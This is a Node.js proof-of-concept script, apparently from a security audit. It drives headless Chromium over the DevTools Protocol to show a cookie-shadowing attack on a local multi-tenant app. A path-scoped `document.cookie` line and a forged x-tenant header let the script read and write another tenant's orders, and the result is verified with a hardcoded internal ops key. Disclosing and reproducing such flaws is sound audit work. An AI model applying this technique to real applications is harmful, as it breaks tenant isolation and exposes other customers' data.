// The attack as a real browser conducts it. Chromium is driven over CDP, so the
// cookie jar, the RFC 6265 ordering and the Cookie header are the browser's
// own; the printed header is captured from the network event, not composed
// here. The attacker's whole input is one `document.cookie` line and one fetch
// header.
//
//   node audit/repro/browser-attack-cdp.mjs [port]   (default 3210)
import { spawn } from "node:child_process";
import { mkdtempSync, readdirSync, rmSync } from "node:fs";
import http from "node:http";
import { join } from "node:path";

const port = Number(process.argv[2] ?? 3210);
const opsPort = port + 50;
const opsKey = process.env.OPS_KEY ?? "inner-zone-9f2c";
const origin = `http://127.0.0.1:${port}`;
const profile = mkdtempSync("/tmp/opencode/attack-profile-");

const ask = (where, method, path, headers, body) =>
  new Promise((resolve, reject) => {
    const outgoing = http.request(
      { host: "127.0.0.1", port: where, method, path, headers, body },
      (response) => {
        let received = "";
        response.setEncoding("utf8");
        response.on("data", (chunk) => (received += chunk));
        response.on("end", () => resolve(`${response.statusCode} ${received}`));
      },
    );
    outgoing.on("error", reject);
    outgoing.end();
  });
const askOps = (path, tenant) =>
  ask(opsPort, "GET", path, { "x-internal-key": opsKey, "x-tenant": tenant });

const chromePath = () => {
  const root = `${process.env.HOME}/.cache/ms-playwright`;
  const build = readdirSync(root)
    .filter((name) => /^chromium-\d+$/.test(name))
    .sort()
    .at(-1);
  const layout = readdirSync(join(root, build)).find((name) => name.startsWith("chrome-linux"));
  return join(root, build, layout, "chrome");
};

const chrome = spawn(
  chromePath(),
  [
    "--headless=new",
    "--no-sandbox",
    "--disable-gpu",
    "--no-first-run",
    "--no-default-browser-check",
    "--remote-debugging-port=0",
    `--user-data-dir=${profile}`,
    "about:blank",
  ],
  { stdio: ["ignore", "pipe", "pipe"] },
);

try {
  const browserSocket = await new Promise((resolve, reject) => {
    let log = "";
    chrome.stderr.on("data", (chunk) => {
      log += chunk;
      const found = /DevTools listening on (ws:\/\/\S+)/.exec(log);
      if (found) resolve(found[1]);
    });
    chrome.on("exit", (code) => reject(new Error(`chrome exited ${code}: ${log}`)));
  });

  const getJson = (path) =>
    new Promise((resolve, reject) => {
      const { hostname, port: browserPort } = new URL(browserSocket);
      http
        .get({ hostname, port: browserPort, path }, (response) => {
          let body = "";
          response.on("data", (chunk) => (body += chunk));
          response.on("end", () => resolve(JSON.parse(body)));
        })
        .on("error", reject);
    });

  const pages = await getJson("/json/list");
  const socket = new WebSocket(pages.find((page) => page.type === "page").webSocketDebuggerUrl);
  await new Promise((resolve) => socket.addEventListener("open", resolve));

  let nextId = 0;
  const pending = new Map();
  const events = [];
  socket.addEventListener("message", (message) => {
    const data = JSON.parse(message.data);
    if (data.id !== undefined) {
      pending.get(data.id)?.(data);
      pending.delete(data.id);
    } else events.push(data);
  });
  const send = (method, params = {}) =>
    new Promise((resolve) => {
      const id = ++nextId;
      pending.set(id, resolve);
      socket.send(JSON.stringify({ id, method, params }));
    });
  const waitFor = async (name) => {
    for (let tries = 0; tries < 200; tries += 1) {
      const found = events.find((event) => event.method === name);
      if (found) return found.params;
      await new Promise((resolve) => setTimeout(resolve, 25));
    }
    throw new Error(`no ${name}`);
  };
  const evaluate = async (expression) => {
    const answer = await send("Runtime.evaluate", {
      expression,
      awaitPromise: true,
      returnByValue: true,
    });
    return answer.result.result.value;
  };
  const sentCookies = async () => {
    await new Promise((resolve) => setTimeout(resolve, 150));
    return events
      .filter((event) => event.method === "Network.requestWillBeSentExtraInfo")
      .map((event) => event.params.headers.Cookie ?? "")
      .filter(Boolean);
  };

  await ask(opsPort, "POST", "/reset", { "x-internal-key": opsKey });
  await send("Page.enable");
  await send("Runtime.enable");
  await send("Network.enable");
  await send("Page.navigate", { url: `${origin}/tenant` });
  await waitFor("Page.loadEventFired");

  events.length = 0;
  const honest = await evaluate(`
    (async () => {
      document.cookie = "tenant=acme; path=/";
      return fetch("/api/orders").then((response) => response.text());
    })()
  `);
  const honestCookies = await sentCookies();

  events.length = 0;
  const attack = await evaluate(`
    (async () => {
      document.cookie = "tenant=none; path=/api";
      const read = await fetch("/api/orders").then((response) => response.text());
      const write = await fetch("/api/orders", {
        method: "POST",
        headers: { "x-tenant": "victim" },
        body: "attacker-row",
      }).then((response) => response.text());
      return { read, write };
    })()
  `);
  const attackCookies = await sentCookies();
  const serviceVictim = await askOps("/orders", "victim");
  const victimRead = await ask(port, "GET", "/api/orders", {
    cookie: "tenant=acme; tenant=victim",
  });

  console.log(`$ node audit/repro/browser-attack-cdp.mjs ${port}`);
  console.log(`# chromium holds the jar; the Cookie lines are captured off the wire`);
  console.log(`  document.cookie = "tenant=acme; path=/"`);
  console.log(`  Cookie: ${honestCookies.at(-1)}`);
  console.log(`  GET /api/orders -> ${honest}`);
  console.log(
    `\n  document.cookie = "tenant=none; path=/api"   <- one line, any script on the origin`,
  );
  console.log(`  Cookie: ${attackCookies.at(-1)}   <- /api first, per RFC 6265 5.4`);
  console.log(`  GET  /api/orders -> ${attack.read}`);
  console.log(`  POST /api/orders  x-tenant: victim -> ${attack.write}`);

  console.log(`\n# the victim: no browser, no attacker input`);
  console.log(`  the data service, asked with its own key -> ${serviceVictim}`);
  console.log(`  GET /api/orders as the victim -> ${victimRead}`);

  socket.close();
} finally {
  chrome.kill();
  await new Promise((resolve) => chrome.on("exit", resolve));
  rmSync(profile, { recursive: true, force: true, maxRetries: 10, retryDelay: 100 });
}
